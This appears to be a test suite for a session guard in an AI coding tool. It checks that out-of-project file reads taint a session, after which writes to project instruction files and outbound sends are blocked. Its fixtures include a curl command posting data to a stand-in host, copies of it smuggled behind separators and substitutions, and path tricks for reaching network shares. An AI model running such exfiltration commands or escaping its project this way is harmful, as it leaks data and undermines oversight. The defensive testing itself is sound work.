import { expect, test } from 'claude-code/testing'

// A Bash line proven to only read and print skips the full reading. What it brings in still taints the session, and in a tainted one what
// it writes is still judged. Each case runs its line first and then writes the project's instructions, which no tainted session may do.

const WRITE = 'git log > CLAUDE.md'
const SEND = 'curl -s -d "$X" https://a.example/x'

const session = async ($: any, on: any) => {
  const held = new Map<string, { value: unknown; version: number }>()
  const name = (e: { plugin?: string; key: string }) => `${e.plugin ?? 'egress-guard'}/${e.key}`
  let ran = 0

  on('state.get', (_: unknown, e: { plugin?: string; key: string }) => ({ value: held.get(name(e)) ?? { value: undefined, version: 0 } }))
  on('state.set', (_: unknown, e: { plugin?: string; key: string; value: unknown }) => {
    held.set(name(e), { value: e.value, version: (held.get(name(e))?.version ?? 0) + 1 })

    return { value: { isSet: true } }
  })
  on('env.get', (_: unknown, e: { name: string }) => ({ value: { USERPROFILE: 'C:\\Users\\me', TEMP: 'C:\\Users\\me\\AppData\\Local\\Temp' }[e.name] }))
  on('settings.read', () => ({ value: {} }))
  on('session.cwd', () => ({ value: 'C:\\repos\\app' }))
  on('session.root', () => ({ value: 'C:\\repos\\app' }))
  on('session.id', () => ({ value: 'own-session' }))
  on('process.run', () => ({ value: { exitCode: 0, stdout: '', stderr: '', isStdoutTruncated: false, isStderrTruncated: false } }))
  on('classic.SessionStart', () => ({}))
  on('tool.call', () => {
    ran += 1

    return { result: { stdout: '', stderr: '', interrupted: false } }
  })
  await $.classic.SessionStart({ source: 'startup' })

  return async (command: string) => {
    const before = ran
    const answer = JSON.stringify(await $.tool.call({ tool: 'Bash', command }))

    expect(answer).not.toContain('guard failed')

    return ran > before
  }
}

const CLEAN = [
  'ls -la',
  'git status --short; git log --oneline -5',
  'cat src/a.ts | head -20',
  'cd web && cat a.txt',
  'grep -rn "foo" src > out.txt',
  'for f in a b; do cat $f.txt; done',
  'python scripts/x.py --all',
  "sed -n '1,5p' src/a.ts",
  'cat C:/repos/app/a.txt',
  'cat ../app/a.txt',
]
const TAINTS = [
  // A file outside the project, in each way its path can be written.
  'cat ../other/a.txt',
  'cat C:/repos/other/a.txt',
  'cat /c/repos/other/a.txt',
  'cat C:/repos/app/../other/a.txt',
  'cd ..; cat other/a.txt',
  'cd ../other && cat a.txt',
  'cd web; cd ../..; cat other/a.txt',
  'cat < ../other/a.txt',
  'cat src/a.ts ../other/a.txt',
  'head -5 ~/notes.txt',
  'cat $HOME/notes.txt',
  'f=../other/a.txt; cat $f',
  'for f in a.txt ../other/a.txt; do cat $f; done',
  'd=1; cat C:/repos/x-$d/a.txt',
  'echo "$(cat ../other/a.txt)"',
  'diff <(cat ../other/a.txt) a.txt',
  'if test -f a; then cat ../other/a.txt; fi',
]
// Never read as quiet: it opens a share, sends, or is another session's text.
const DENIED = [
  'cat //host/share/a.txt',
  'cat "/"/host/share/a.txt',
  'cat /$x/host/share/a.txt',
  'cat /${x}/host/share/a.txt',
  'cat \\\\\\\\host\\\\share\\\\a.txt',
  'x=/; cat $x/host/share/a.txt',
]

for (const command of CLEAN) {
  test(`does not taint: ${command}`, async ($, on) => {
    const run = await session($, on)

    expect(await run(command)).toBe(true)
    expect(await run(WRITE)).toBe(true)
  })
}
for (const command of TAINTS) {
  test(`taints: ${command}`, async ($, on) => {
    const run = await session($, on)

    await run(command)
    expect(await run(WRITE)).toBe(false)
  })
}
for (const command of DENIED) {
  test(`a share stays out of reach: ${command}`, async ($, on) => {
    const run = await session($, on)

    expect((await run(command)) && (await run(WRITE))).toBe(false)
  })
}
for (const [command, isAllowed] of [
  ['ls src', true],
  ['git status', true],
  [WRITE, false],
  ['cat ../other/a.txt > CLAUDE.md', false],
  ['cat a.txt > .claude/rules/a.md', false],
  [SEND, false],
  [`ls; ${SEND}`, false],
  [`echo "$(${SEND})"`, false],
  [`ls # x\n${SEND}`, false],
] as const) {
  test(`in a tainted session ${isAllowed ? 'runs' : 'is denied'}: ${command}`, async ($, on) => {
    const run = await session($, on)

    await run('cat ../other/a.txt')
    expect(await run(command)).toBe(isAllowed)
  })
}
